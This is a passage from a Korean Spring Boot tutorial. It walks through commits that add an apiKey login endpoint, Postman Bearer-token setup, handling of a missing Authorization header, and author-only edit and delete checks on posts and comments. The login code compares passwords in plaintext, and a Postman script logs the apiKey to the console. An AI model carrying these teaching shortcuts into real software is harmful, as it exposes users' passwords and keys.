019에서 적어 둔 로그인 테스트가 요구하는 것(메서드 이름 `login`, 200, `200-1`, 환영 메시지, `data.item`과 `data.apiKey`)을 그대로 구현합니다. 테스트 코드는 바뀌지 않습니다. 이제 아이디·비밀번호로 로그인해서 자기 `apiKey`를 받고, 그 값으로 15강의 글 작성 API를 쓸 수 있습니다.

#### 코드 상세 설명

> 줄 번호는 020 커밋(원본 태그 020-2) 시점의 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**`ApiV1MemberController.java`**

```java
60      public record MemberLoginReqBody(
61              @NotBlank
62              @Size(min = 2, max = 30)
63              String username,
64              @NotBlank
65              @Size(min = 2, max = 30)
66              String password
67      ) {
68      }
69
70      public record MemberLoginResBody(
71              MemberDto item,
72              String apiKey
73      ) {
74      }
75
76      @PostMapping("/login")
77      @Transactional(readOnly = true)
78      public RsData<MemberLoginResBody> login(
79              @RequestBody @Valid MemberLoginReqBody reqBody
80      ) {
81          Member member = memberService.findByUsername(reqBody.username())
82                  .orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 아이디입니다."));
83
84          if (!member.getPassword().equals(reqBody.password()))
85              throw new ServiceException("401-2", "비밀번호가 일치하지 않습니다.");
86
87          return new RsData<>(
88                  "200-1",
89                  "%s님 환영합니다.".formatted(member.getName()),
90                  new MemberLoginResBody(
91                          new MemberDto(member),
92                          member.getApiKey()
93                  )
94          );
95      }
```

- **[60~68]** 로그인 요청 본문. 회원가입 본문(`MemberJoinReqBody`)에서 `nickname`만 뺀 모양이고, 검증 규칙(`@NotBlank`, 2~30글자)도 같습니다.
- **[70~74]** 로그인 응답의 `data` 부분. `item`(회원 정보, 18강의 `MemberDto`)과 `apiKey` 두 필드를 가진 `record`입니다. 019 테스트의 `$.data.item.*`, `$.data.apiKey` 경로가 이 구조에서 나옵니다.
  - `apiKey`를 `MemberDto`에 넣지 않고 따로 둔 덕분에, `MemberDto`를 쓰는 다른 응답(회원가입 등)에는 `apiKey`가 실리지 않습니다. `apiKey`는 본인이 로그인했을 때만 받습니다.
- **[76]** `@PostMapping("/login")`: 클래스 주소와 합쳐 `POST /api/v1/members/login`입니다.
- **[77]** `@Transactional(readOnly = true)`: 로그인은 조회만 하고 DB를 바꾸지 않으므로 읽기 전용 트랜잭션으로 둡니다.
- **[81~82]** 아이디로 회원을 찾고, 없으면 `401-1`(`존재하지 않는 아이디입니다.`). `orElseThrow`는 `Optional`이 비어 있을 때 람다가 만든 예외를 던집니다.
- **[84~85]** 비밀번호가 다르면 `401-2`(`비밀번호가 일치하지 않습니다.`). 14강까지 글 작성에서 하던 `username`/`password` 확인이 이제 로그인 한 곳으로 모였습니다. 두 경우 모두 `GlobalExceptionHandler`가 401로 응답하고, `resultCode` 뒷자리로 원인을 구분합니다(12강).
- **[87~94]** 확인이 끝나면 `200-1`, 환영 메시지, 그리고 `MemberLoginResBody(회원 정보, apiKey)`를 돌려줍니다. `ResponseAspect`가 `resultCode` 앞자리를 보고 HTTP 상태를 200으로 맞춥니다.

| 경우 | 요청 본문 (`POST /api/v1/members/login`) | 응답 |
|---|---|---|
| 성공 | `{"username": "user1", "password": "1234"}` | 200, `200-1`, `유저1님 환영합니다.`, `data.item`(회원 정보) + `data.apiKey` |
| 없는 아이디 | `{"username": "nouser", "password": "1234"}` | 401, `401-1`, `존재하지 않는 아이디입니다.` |
| 비밀번호 틀림 | `{"username": "user1", "password": "0000"}` | 401, `401-2`, `비밀번호가 일치하지 않습니다.` |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 21강: Postman 콜렉션 변수 `apiKey` (커밋 없음)

20강에서 로그인하면 `apiKey`를 돌려받게 됐습니다. 21강은 코드 대신 Postman 쪽을 정리합니다. 요청마다 `apiKey` 값을 직접 붙여 넣는 대신 콜렉션 변수 하나에 담아 두고 모든 요청이 그 변수를 쓰게 합니다.

1. 콜렉션 설정의 **Variables** 탭에서 변수 `apiKey`를 만듭니다.
2. 모든 요청의 파라미터에 `?apiKey={{apiKey}}`를 붙입니다. `{{변수명}}`은 Postman이 요청을 보낼 때 변수 값으로 바꿔 줍니다.
3. 다른 회원으로 바꾸려면 `로그인` 요청을 보낸 뒤 응답의 `apiKey` 값을 콜렉션 변수 `apiKey`에 **손으로** 붙여 넣어야 합니다. 이 수작업은 22강에서 자동화합니다.

## 22강: 로그인하면 `apiKey` 변수가 자동으로 바뀌게 (커밋 없음)

21강에서는 로그인 후 `apiKey`를 콜렉션 변수에 직접 옮겨 적어야 했습니다. 22강에서는 `로그인` 요청에 응답 후 실행되는 스크립트(Postman의 **Scripts > Post-response**)를 달아 이 일을 자동으로 처리합니다.

1. `로그인` 요청의 Post-response 스크립트 칸에 아래 코드를 넣습니다.
2. 이제 `로그인` 요청이 성공(200)할 때마다 응답의 `data.apiKey`가 콜렉션 변수 `apiKey`에 저장되고, 다른 요청들은 `{{apiKey}}`로 그 값을 바로 씁니다.

```js
// 200(OK)이 아니면 바로 종료
if (pm.response.code !== 200) {
  console.log(`응답 코드가 200이 아님: ${pm.response.code}`);
  return;
}

// 200일 때만 apiKey 추출
const apiKey = pm.response.json()?.data?.apiKey;

if (!apiKey) {
  console.warn("apiKey가 응답에 없습니다.");
  return;
}

// 컬렉션 변수 저장
pm.collectionVariables.set("apiKey", apiKey);
console.log(`apiKey 교체 : ${apiKey}`);
```

- 로그인 실패(예: 비밀번호 틀림)면 응답 코드가 200이 아니므로 변수를 건드리지 않습니다. 기존 로그인 상태가 실패한 요청 때문에 지워지지 않게 하려는 것입니다.
- `?.`(옵셔널 체이닝)은 `data`가 없을 때 오류 대신 `undefined`를 돌려줍니다.
- `console.log` 출력은 Postman 하단의 Console 창에서 볼 수 있습니다.

## 23강: 인증 정보는 `Authorization` 헤더에

지금까지 글 작성 API는 `apiKey`를 `?apiKey=...` 쿼리 파라미터로 받았습니다. 하지만 API에서 인증 정보는 보통 HTTP **헤더**의 `Authorization` 키에 담습니다. 주소(URL)에 섞이지 않고, 요청 본문과도 분리되어 "이 요청을 누가 보냈는가"를 따로 전달하는 자리이기 때문입니다.

HTTP 헤더는 일종의 해시맵입니다. `Content-Type: application/json`, `Authorization: Bearer token123`처럼 이름(키)과 값의 쌍으로 이루어지고, 이름은 대소문자를 구분하지 않습니다. 요청과 응답 모두에 붙으며 인증(`Authorization`, `Cookie`), 콘텐츠 정보(`Content-Type`), 캐싱(`Cache-Control`), CORS(`Access-Control-Allow-Origin`) 등 여러 용도로 씁니다. `X-`로 시작하는 커스텀 헤더를 직접 만들 수도 있습니다.

값 앞의 **`Bearer`** 는 "소지자"라는 뜻입니다. 현금처럼, 이 토큰을 **가지고 있는 사람이면 누구든** 리소스에 접근할 수 있다는 의미의 인증 방식 이름입니다. 그래서 헤더 값은 `Bearer {apiKey}` 형태가 됩니다. 이 강은 커밋 하나(021)로 글 작성 API만 바꿉니다.

### 커밋 021: 글 작성 시 `apiKey`를 `Authorization: Bearer` 헤더로 받음 (23강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `write`가 쿼리 파라미터 `apiKey` 대신 `Authorization` 헤더를 받고, 값에서 `Bearer `를 떼어 `apiKey`를 얻음 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 작성 테스트 4개(`t1`, `t7`, `t8`, `t9`)가 `?apiKey=` 대신 `Authorization` 헤더로 `apiKey`를 보냄 |

인증 정보를 주소(`?apiKey=...`)가 아니라 HTTP 헤더 `Authorization: Bearer {apiKey}`로 받도록 바꿉니다. 회원을 찾고 글을 쓰는 이후 흐름은 그대로입니다.

#### 코드 상세 설명

> 줄 번호는 021 커밋(원본 태그 023) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
79      @PostMapping
80      @Transactional
81      @Operation(summary = "작성")
82      public RsData<PostDto> write(
83              @RequestBody @Valid PostWriteReqBody reqBody,
84              @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
85      ) {
86          String apiKey = authorization.replace("Bearer ", "");
87          Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
```

- **[84]** 바뀌기 전에는 `String apiKey`를 `@RequestParam` 같은 바인딩 어노테이션 없이 받았기 때문에 스프링이 같은 이름의 쿼리 파라미터(`?apiKey=...`)에서 값을 채웠습니다. 이제는 `@RequestHeader("Authorization")`로 **요청 헤더 `Authorization`의 값**을 받습니다. `@RequestHeader`는 기본적으로 필수(`required = true`)라서 헤더가 없으면 예외가 납니다(25강에서 처리). 헤더가 선택이면 `required = false`, 기본값이 필요하면 `defaultValue`를 줄 수 있습니다.
  - 매개변수 이름이 `authorization`으로 바뀐 것은 이제 받는 값이 `apiKey` 자체가 아니라 `"Bearer {apiKey}"` 문자열 전체이기 때문입니다.
  - `@NotBlank @Size(min = 30, max = 50)` 검증은 그대로 남아 있습니다. `apiKey`(UUID 36자)에 `Bearer `(7자)가 붙어 43자가 되므로 이 범위 안에 들어옵니다.
- **[86]** 헤더 값 `"Bearer 1234..."`에서 앞의 `"Bearer "`를 빈 문자열로 바꿔 `apiKey`만 남깁니다.
- **[87]** 그 아래는 17강부터 쓰던 코드 그대로입니다. `apiKey`로 회원을 찾고, 없으면 `401-1`을 던집니다.

**② `ApiV1PostControllerTest.java`**

```java
38      @Test
39      @DisplayName("글 작성")
40      void t1() throws Exception {
41          Member actor = memberService.findByUsername("user1").get();
42          String actorApiKey = actor.getApiKey();
43  
44          ResultActions resultActions = mvc
45                  .perform(
46                          post("/api/v1/posts")
47                                  .header("Authorization", "Bearer " + actorApiKey)
...
75      @Test
76      @DisplayName("글 작성, without title")
77      void t7() throws Exception {
78          Member actor = memberService.findByUsername("user1").get();
79          String actorApiKey = actor.getApiKey();
80  
81          ResultActions resultActions = mvc
82                  .perform(
83                          post("/api/v1/posts")
84                                  .header("Authorization", "Bearer " + actorApiKey)
```

- **[46~47]** `t1`은 주소에서 `?apiKey=`를 빼고, MockMvc의 `.header(이름, 값)`으로 `Authorization: Bearer {apiKey}` 헤더를 붙입니다. 검증하는 내용(201 응답, 작성된 글 정보)은 그대로입니다.
- **[78~79, 84]** 제목/내용이 비었거나(`t7`, `t8`) JSON 문법이 틀린(`t9`) 경우의 테스트에는 원래 인증 정보가 없었습니다. 이제 이 테스트들도 `user1`의 `apiKey`를 꺼내 헤더에 넣습니다. 로그인한 회원이 정상적으로 요청했지만 **본문만 잘못된** 상황을 만들어, 기대하는 `400-1` 응답(본문 검증 실패 메시지)을 확인하도록 맞춘 것입니다. `t8`, `t9`도 같은 모양으로 바뀌었습니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 정상 | `POST /api/v1/posts` + `Authorization: Bearer {user1의 apiKey}` | `201`, `201-1` |
| DB에 없는 apiKey | `Authorization: Bearer {형식만 맞는 다른 문자열}` | `401`, `401-1 존재하지 않는 apiKey 입니다.` |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 24강: Postman은 `Authorization` 탭에서 설정 (커밋 없음)

23강부터 서버가 `apiKey`를 `Authorization: Bearer {apiKey}` 헤더로 받습니다. Postman에서 이 헤더를 **Headers** 탭에 직접 적을 수도 있지만, `Authorization` 헤더는 전용 탭에서 설정하는 것이 정석입니다.

1. **Headers** 탭에 직접 넣었던 `Authorization` 항목을 지웁니다.
2. **Authorization** 탭에서 Auth Type을 `Bearer Token`으로 고릅니다.
3. `Token` 칸에 `{{apiKey}}`를 넣습니다. Postman이 요청을 보낼 때 `Authorization: Bearer <apiKey 값>` 헤더를 알아서 만들어 줍니다(`Bearer ` 접두어를 직접 쓰지 않아도 됩니다).

## 25강: `Authorization` 헤더가 없을 때의 응답 정리

23강에서 `@RequestHeader("Authorization")`로 헤더를 받게 했는데, 이 헤더는 기본적으로 **필수**입니다. 요청에 `Authorization` 헤더가 아예 없으면 컨트롤러 메서드가 실행되기도 전에 스프링이 `MissingRequestHeaderException`을 던집니다. 이 예외는 아직 `GlobalExceptionHandler`가 처리하지 않으므로, 클라이언트는 우리가 정한 `RsData` 형식이 아닌 응답을 받게 됩니다.

25강은 이 예외를 잡아 다른 검증 실패와 같은 모양(`400-1`, `필드-규칙-메시지`)의 응답으로 바꿉니다. 커밋 하나(022)입니다.

### 커밋 022: `MissingRequestHeaderException`을 `400-1` 응답으로 처리 (25강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/global/globalExceptionHandler/GlobalExceptionHandler.java` | `MissingRequestHeaderException` 처리 메서드와 import 추가 |

필수 헤더(`Authorization`)가 빠진 요청이 들어왔을 때, 스프링 기본 오류 응답 대신 우리 `RsData` 형식의 `400-1` 응답을 돌려주게 합니다.

#### 코드 상세 설명

> 줄 번호는 022 커밋(원본 태그 025) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `GlobalExceptionHandler.java`**

```java
12  import org.springframework.web.bind.MissingRequestHeaderException;
...
62      @ExceptionHandler(MethodArgumentNotValidException.class)
63      public ResponseEntity<RsData<Void>> handle(MethodArgumentNotValidException ex) {
...
69                  .map(error -> error.getField() + "-" + error.getCode() + "-" + error.getDefaultMessage())
...
93      @ExceptionHandler(MissingRequestHeaderException.class)
94      public ResponseEntity<RsData<Void>> handle(MissingRequestHeaderException ex) {
95          return new ResponseEntity<>(
96                  new RsData<>(
97                          "400-1",
98                          "%s-%s-%s".formatted(
99                                  ex.getHeaderName(),
100                                 "NotBlank",
101                                 ex.getLocalizedMessage()
102                         )
103                 ),
104                 BAD_REQUEST
105         );
106     }
```

- **[12]** 스프링이 `@RequestHeader`로 지정한 필수 헤더가 요청에 없을 때 던지는 예외 클래스입니다. 이 예외는 컨트롤러 메서드에 넘길 인자를 준비하는 단계에서 발생하므로, 컨트롤러 안의 코드는 실행되지 않습니다.
- **[93]** `@ExceptionHandler(MissingRequestHeaderException.class)`: 이 클래스(`@RestControllerAdvice`)에 이미 있던 다른 처리기들처럼, 어느 컨트롤러에서든 이 예외가 나면 이 메서드가 응답을 만듭니다. 메서드 이름은 모두 `handle`이고 매개변수 타입으로 구분됩니다(오버로딩).
- **[95, 104]** `ResponseEntity`로 감싸 HTTP 상태 코드를 `400 BAD_REQUEST`로 정합니다.
- **[97~102]** 결과 코드는 다른 입력 검증 실패와 같은 `400-1`이고, 메시지는 `헤더이름-NotBlank-예외메시지` 형식입니다.
  - `ex.getHeaderName()`: 빠진 헤더 이름, 여기서는 `Authorization`.
  - `"NotBlank"`: 헤더가 "비어 있으면 안 된다"는 위반이라는 뜻으로 고정 문자열을 넣었습니다.
  - `ex.getLocalizedMessage()`: 스프링이 만든 예외 메시지(`Required request header 'Authorization' for method parameter type String is not present` 형태)입니다.
- **[62~69]** 이 형식은 위쪽 `MethodArgumentNotValidException` 처리기의 `필드-규칙-메시지`(예: `title-NotBlank-must not be blank`)와 모양을 맞춘 것입니다. 본문 필드가 빠졌든 헤더가 빠졌든 클라이언트는 같은 형식의 오류를 받게 됩니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 헤더 없음 | `POST /api/v1/posts` (Authorization 헤더 없음) | `400`, `resultCode: 400-1`, `msg: Authorization-NotBlank-Required request header 'Authorization' ... is not present` |
| 헤더 있음 | `Authorization: Bearer {apiKey}` | 23강과 같음 |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 26강: Postman 인증정보 상속 (커밋 없음)

24강 방식대로라면 요청마다 Authorization 탭을 설정해야 합니다. Postman은 인증정보를 **콜렉션 → 폴더 → 요청** 순서로 물려주므로, 콜렉션에 한 번만 설정하면 됩니다.

1. 콜렉션 설정의 **Authorization** 탭에서 `Bearer Token`, Token `{{apiKey}}`를 설정합니다.
2. 각 요청(과 폴더)의 Authorization 탭은 `Inherit auth from parent`로 둡니다. 그러면 부모(폴더, 그 위의 콜렉션)의 설정을 그대로 씁니다.

우선순위는 가까운 쪽이 이깁니다.

| 순위 | 설정 위치 | 적용 범위 |
|---|---|---|
| 1 (가장 높음) | 요청에 개별 설정 | 그 요청만 |
| 2 | 폴더에 개별 설정 | 그 폴더 안의 요청들 |
| 3 (가장 낮음) | 콜렉션 공통 설정 | 상속받는 모든 요청 |

예를 들어 콜렉션에 기본 토큰을 두고, 특정 폴더나 요청만 다른 회원의 토큰으로 바꿔 테스트할 수 있습니다.

## 27강: 글 수정에 인증과 인가(권한 체크) 추가

지금까지 인증 정보를 받는 곳은 글 작성뿐이라, 글 수정은 누구나(심지어 로그인하지 않아도) 할 수 있었습니다. 27강은 글 수정에도 `Authorization` 헤더를 받고, 한 걸음 더 나아가 **이 사람이 이 글을 고칠 자격이 있는지**까지 확인합니다.

여기서 두 용어를 구분합니다.

- **인증(Authentication)**: 사용자가 **누구인지** 확인하는 과정입니다. 아이디·비밀번호 입력, 토큰(지금은 `apiKey`) 검증으로 신원을 증명합니다. 실패하면 `401`을 씁니다.
- **인가(Authorization)**: 인증된 사용자가 그 리소스에 **접근할 권한이 있는지** 확인하는 과정, 즉 권한 체크입니다. 예: 본인만 글 수정 가능, 관리자만 글 삭제 가능. 실패하면 `403`을 씁니다.

헤더 이름은 `Authorization`이지만 실제로 담기는 것은 인증 정보라는 점이 헷갈리기 쉬우니 주의하세요. 커밋 하나(023)입니다.

### 커밋 023: 글 수정에 인증 헤더와 작성자 권한 체크 추가 (27강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `modify`가 `Authorization` 헤더를 받아 회원을 찾고(인증), 그 회원이 글 작성자가 아니면 `403-1`을 던짐(인가) |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 수정 테스트 `t2`가 1번 글 작성자의 `apiKey`를 헤더로 보냄 |

글 수정에 처음으로 **인가(권한 체크)** 가 들어갑니다. 인증에 실패하면 `401-1`, 인증은 됐지만 작성자가 아니면 `403-1`입니다.

#### 코드 상세 설명

> 줄 번호는 023 커밋(원본 태그 027) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
109     @PutMapping("/{id}")
110     @Transactional
111     @Operation(summary = "수정")
112     public RsData<Void> modify(
113             @PathVariable int id,
114             @RequestBody @Valid PostModifyReqBody reqBody,
115             @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
116     ) {
117         String apiKey = authorization.replace("Bearer ", "");
118         Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
119 
120         Post post = postService.findById(id).get();
121 
122         if (!actor.equals(post.getAuthor()))
123             throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
124 
125         postService.modify(post, reqBody.title, reqBody.content);
```

- **[115~118]** **인증** 부분입니다. 23강의 글 작성과 똑같이 `Authorization` 헤더를 받아 `Bearer `를 떼고 `apiKey`로 요청한 회원(`actor`)을 찾습니다. 못 찾으면 `401-1`입니다.
- **[122~123]** **인가** 부분입니다. 요청한 회원이 이 글의 작성자(`post.getAuthor()`)와 같은 회원이 아니면 `403-1 글 수정 권한이 없습니다.`를 던집니다. `ServiceException`은 `GlobalExceptionHandler`가 결과 코드 앞 숫자(`403`)를 HTTP 상태 코드로 써서 응답합니다.
  - 비교에 `==`가 아니라 `equals()`를 씁니다. `==`는 두 변수가 **같은 객체**인지를 보지만, 같은 회원이라도 서로 다른 경로로 불러온 객체일 수 있습니다. 엔티티의 공통 부모 `BaseEntity`에 정의된 `equals()`는 **같은 타입이고 `id`가 같으면** 같은 회원으로 판단하고, `hashCode()`도 같은 `id`로 계산합니다.
- **[120, 125]** 권한 확인을 통과한 경우에만 실제 수정이 일어납니다.

**② `ApiV1PostControllerTest.java`**

```java
167     @Test
168     @DisplayName("글 수정")
169     void t2() throws Exception {
170         int id = 1;
171         Post post = postService.findById(id).get();
172         Member actor = post.getAuthor();
173         String actorApiKey = actor.getApiKey();
174 
175         ResultActions resultActions = mvc
176                 .perform(
177                         put("/api/v1/posts/" + id)
178                                 .header("Authorization", "Bearer " + actorApiKey)
```

- **[171~173]** 아무 회원이 아니라 **1번 글의 작성자**를 꺼내 그 회원의 `apiKey`를 씁니다. 이제 작성자가 아니면 수정이 막히므로, 정상 수정을 확인하는 테스트는 반드시 작성자로 요청해야 합니다.
- **[178]** 그 `apiKey`를 `Authorization` 헤더로 보냅니다. 기대하는 결과(`200`, `200-1`, `1번 글이 수정되었습니다.`)는 그대로입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 작성자가 수정 | `PUT /api/v1/posts/1` + 작성자의 apiKey | `200`, `200-1` |
| 다른 회원이 수정 | `PUT /api/v1/posts/1` + 다른 회원의 apiKey | `403`, `403-1 글 수정 권한이 없습니다.` |
| 없는 apiKey | 형식만 맞는 다른 문자열 | `401`, `401-1` |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 28강: 글 삭제에도 권한 체크

27강에서 글 수정에 넣은 "헤더로 인증 → 작성자인지 인가" 흐름을 글 삭제에도 똑같이 넣습니다. 이제 글 작성·수정·삭제가 모두 인증 정보를 요구합니다. 커밋 하나(024)입니다.

### 커밋 024: 글 삭제에 인증 헤더와 작성자 권한 체크 추가 (28강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/post/controller/ApiV1PostController.java` | `delete`가 `Authorization` 헤더로 회원을 찾고, 작성자가 아니면 `403-1`을 던짐 |
| `src/test/java/com/back/domain/post/post/controller/ApiV1PostControllerTest.java` | 글 삭제 테스트 `t3`가 1번 글 작성자의 `apiKey`를 헤더로 보냄 |

27강의 글 수정과 같은 인증·인가 코드를 글 삭제에 넣습니다.

#### 코드 상세 설명

> 줄 번호는 024 커밋(원본 태그 028) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostController.java`**

```java
54      @DeleteMapping("/{id}")
55      @Transactional
56      @Operation(summary = "삭제")
57      public RsData<Void> delete(
58              @PathVariable int id,
59              @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
60      ) {
61          String apiKey = authorization.replace("Bearer ", "");
62          Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
63  
64          Post post = postService.findById(id).get();
65  
66          if (!actor.equals(post.getAuthor()))
67              throw new ServiceException("403-1", "글 수정 권한이 없습니다.");
68  
69          postService.delete(post);
```

- **[57~60]** 원래 `delete(@PathVariable int id)` 한 줄이던 시그니처에 `Authorization` 헤더 매개변수가 추가되어 여러 줄로 바뀌었습니다.
- **[61~62]** 인증: 헤더에서 `apiKey`를 꺼내 요청한 회원을 찾습니다. 27강과 같습니다.
- **[66~67]** 인가: 요청한 회원이 글 작성자가 아니면 막습니다. 메시지가 `글 수정 권한이 없습니다.`인 것은 수정 쪽 코드를 그대로 가져왔기 때문이며, 이 커밋의 코드는 그 상태 그대로입니다(나중에 36강에서 삭제용 코드·메시지로 정리됩니다).
- **[69]** 권한이 있을 때만 삭제합니다.

**② `ApiV1PostControllerTest.java`**

```java
197     @Test
198     @DisplayName("글 삭제")
199     void t3() throws Exception {
200         int id = 1;
201         Post post = postService.findById(id).get();
202         Member actor = post.getAuthor();
203         String actorApiKey = actor.getApiKey();
204 
205         ResultActions resultActions = mvc
206                 .perform(
207                         delete("/api/v1/posts/" + id)
208                                 .header("Authorization", "Bearer " + actorApiKey)
209                 )
```

- **[201~203, 208]** 27강의 수정 테스트와 같이 1번 글의 작성자를 꺼내 그 `apiKey`로 삭제를 요청합니다. 기대 결과(`200`, `200-1`, `1번 글이 삭제되었습니다.`)는 그대로입니다.

| 경우 | 요청 | 응답 |
|---|---|---|
| 작성자가 삭제 | `DELETE /api/v1/posts/1` + 작성자의 apiKey | `200`, `200-1` |
| 다른 회원이 삭제 | `DELETE /api/v1/posts/1` + 다른 회원의 apiKey | `403`, `403-1` |

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 29강: 댓글 작성자를 실제 로그인 회원으로

지금까지 댓글 작성 API는 인증 정보를 받지 않고 작성자를 임시로 `user1`로 고정해 두었습니다. 29강은 글 작성(23강)과 같은 방식으로 `Authorization` 헤더에서 `apiKey`를 꺼내, **인증된 회원을 댓글 작성자로** 등록합니다. 커밋 하나(025)입니다.

### 커밋 025: 댓글 작성자를 `Authorization` 헤더로 인증한 회원으로 지정 (29강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java` | `write`가 임시로 `user1`을 쓰던 코드를 지우고 `Authorization` 헤더로 회원을 찾음, `ServiceException` import 추가 |
| `src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java` | `MemberService` 주입 추가, 댓글 작성 테스트 `t5`가 `user1`의 `apiKey`를 헤더로 보냄 |

댓글 작성자가 항상 `user1`이던 임시 코드를 없애고, 요청을 보낸 회원이 작성자가 되게 합니다.

#### 코드 상세 설명

> 줄 번호는 025 커밋(원본 태그 029) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostCommentController.java`**

```java
110     @PostMapping
111     @Transactional
112     @Operation(summary = "작성")
113     public RsData<PostCommentDto> write(
114             @PathVariable int postId,
115             @Valid @RequestBody PostCommentWriteReqBody reqBody,
116             @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
117     ) {
118         String apiKey = authorization.replace("Bearer ", "");
119         Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
120 
121         Post post = postService.findById(postId).get();
122 
123         PostComment postComment = postService.writeComment(actor, post, reqBody.content);
```

- **[116]** 글 작성(23강)과 같이 `Authorization` 헤더를 받습니다.
- **[118~119]** 바뀌기 전에는 `Member actor = memberService.findByUsername("user1").get(); // 임시로 작성자를 user1로 지정` 이었습니다. 이제 헤더의 `apiKey`로 실제 요청한 회원을 찾고, 없으면 `401-1`을 던집니다. 이를 위해 `ServiceException` import가 추가됐습니다.
- **[123]** 찾은 회원(`actor`)이 그대로 댓글 작성자로 넘어갑니다. 이 줄은 바뀌지 않았고, 넘어가는 값의 출처만 바뀌었습니다.

**② `ApiV1PostCommentControllerTest.java`**

```java
3   import com.back.domain.member.member.entity.Member;
4   import com.back.domain.member.member.service.MemberService;
...
35      @Autowired
36      private MemberService memberService;
...
146     @Test
147     @DisplayName("댓글 작성")
148     void t5() throws Exception {
149         int postId = 1;
150         Member actor = memberService.findByUsername("user1").get();
151         String actorApiKey = actor.getApiKey();
152 
153         ResultActions resultActions = mvc
154                 .perform(
155                         post("/api/v1/posts/%d/comments".formatted(postId))
156                                 .header("Authorization", "Bearer " + actorApiKey)
```

- **[3~4, 35~36]** 테스트에서 회원을 꺼내려고 `MemberService`를 주입받습니다.
- **[150~151, 156]** `user1`의 `apiKey`를 헤더로 보냅니다. 응답 검증(201, 작성된 댓글의 `authorId`·`authorName` 등)은 그대로이며, 응답의 작성자 정보는 실제로 저장된 댓글의 작성자와 비교합니다.

**테스트 결과**: `./gradlew test` 전체 통과 (16개)

## 30강: 댓글 수정·삭제에도 권한 체크

27·28강에서 글에 한 것을 댓글에도 그대로 적용합니다. 댓글 수정과 삭제 모두 헤더로 인증한 뒤, 요청한 회원이 그 **댓글의 작성자**인지 확인하고 아니면 `403`으로 막습니다. 이로써 글/댓글의 작성·수정·삭제 6개 API가 모두 인증 정보를 요구하게 됩니다. 커밋 하나(026)입니다.

### 커밋 026: 댓글 수정·삭제에 인증 헤더와 작성자 권한 체크 추가 (30강)

**변경 파일**

| 파일 | 무엇이 바뀌었나 |
|---|---|
| `src/main/java/com/back/domain/post/postComment/controller/ApiV1PostCommentController.java` | `delete`, `modify`가 `Authorization` 헤더로 회원을 찾고, 댓글 작성자가 아니면 `403-1`을 던짐 |
| `src/test/java/com/back/domain/post/postComment/controller/ApiV1PostCommentControllerTest.java` | 댓글 삭제 `t3`, 댓글 수정 `t4`가 1번 댓글 작성자의 `apiKey`를 헤더로 보냄 |

27·28강에서 글에 넣은 인증·인가를 댓글 수정·삭제에도 넣습니다. 비교 대상이 글 작성자가 아니라 **댓글 작성자**라는 점만 다릅니다.

#### 코드 상세 설명

> 줄 번호는 026 커밋(원본 태그 030) 시점의 각 파일 기준입니다. 설명 앞의 **[숫자]** 가 그 설명이 가리키는 코드 줄입니다.

**① `ApiV1PostCommentController.java`**

```java
57      @DeleteMapping("/{id}")
58      @Transactional
59      @Operation(summary = "삭제")
60      public RsData<Void> delete(
61              @PathVariable int postId,
62              @PathVariable int id,
63              @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
64      ) {
65          String apiKey = authorization.replace("Bearer ", "");
66          Member actor = memberService.findByApiKey(apiKey).orElseThrow(() -> new ServiceException("401-1", "존재하지 않는 apiKey 입니다."));
67  
68          Post post = postService.findById(postId).get();
69          PostComment postComment = post.findCommentById(id).get();
70  
71          if (!actor.equals(postComment.getAuthor()))
72              throw new ServiceException("403-1", "댓글 삭제 권한이 없습니다.");
...
90      @PutMapping("/{id}")
91      @Transactional
92      @Operation(summary = "수정")
93      public RsData<Void> modify(
94              @PathVariable int postId,
95              @PathVariable int id,
96              @RequestBody @Valid PostCommentModifyReqBody reqBody,
97              @NotBlank @Size(min = 30, max = 50) @RequestHeader("Authorization") String authorization
